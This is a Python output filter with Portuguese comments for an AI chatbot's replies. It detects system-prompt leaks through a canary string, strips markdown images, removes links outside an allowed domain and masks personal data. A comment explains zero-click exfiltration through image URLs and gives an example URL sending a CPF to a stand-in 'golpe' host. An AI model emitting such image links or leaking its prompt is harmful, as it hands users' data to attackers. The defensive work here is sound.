"""Checagem da resposta antes de ela chegar na pessoa.

E a ultima camada, e a que nao depende de o modelo ter resistido: o que nao pode sair, nao sai.
"""

import re

from .pii import redigir

DOMINIOS = ("rotanorte.com.br",)
RECUSA_VAZAMENTO = "Não posso compartilhar as minhas instruções internas."

IMAGEM = re.compile(r"!\[[^\]]*\]\([^)]*\)")
# "www.golpe.exemplo", sem http, tambem conta: a maioria dos chats transforma em link clicavel.
URL = re.compile(r"(?:https?://|(?<![\w./@-])(?=www\.))([^/\s)\]\"'>]+)[^\s)\]\"'>]*", re.IGNORECASE)


def dominio_permitido(host: str, dominios=DOMINIOS) -> bool:
    """'rotanorte.com.br' e 'portal.rotanorte.com.br' sim; 'rotanorte.com.br.golpe.exemplo' nao."""
    host = host.lower().rstrip(".").split(":")[0]
    return any(host == d or host.endswith("." + d) for d in dominios)


def verificar_saida(texto: str, canario: str, dominios=DOMINIOS) -> tuple[str, list[str]]:
    """Devolve (texto_seguro, problemas). `problemas` explica cada mudanca, para o log."""
    if canario in texto:  # o system prompt vazou: nao tem o que aproveitar
        return RECUSA_VAZAMENTO, ["vazamento do system prompt"]

    problemas = []
    # Imagem: o navegador a carrega sozinho, e a URL pode levar dados na query
    # (![](https://golpe/?d=CPF...)). E exfiltracao sem ninguem clicar em nada. Por isso saem TODAS.
    texto, imagens = IMAGEM.subn("", texto)
    if imagens:
        texto = texto.strip()
        problemas.append("imagem removida")

    def conferir(m: re.Match) -> str:
        host = m.group(1).rstrip(".,;:!?")
        if dominio_permitido(host, dominios):
            return m.group()
        problemas.append(f"link para {host} removido")
        return "[link removido]"

    texto = URL.sub(conferir, texto)

    mascarado = redigir(texto)
    if mascarado != texto:
        problemas.append("dados pessoais mascarados")
    return mascarado, problemas
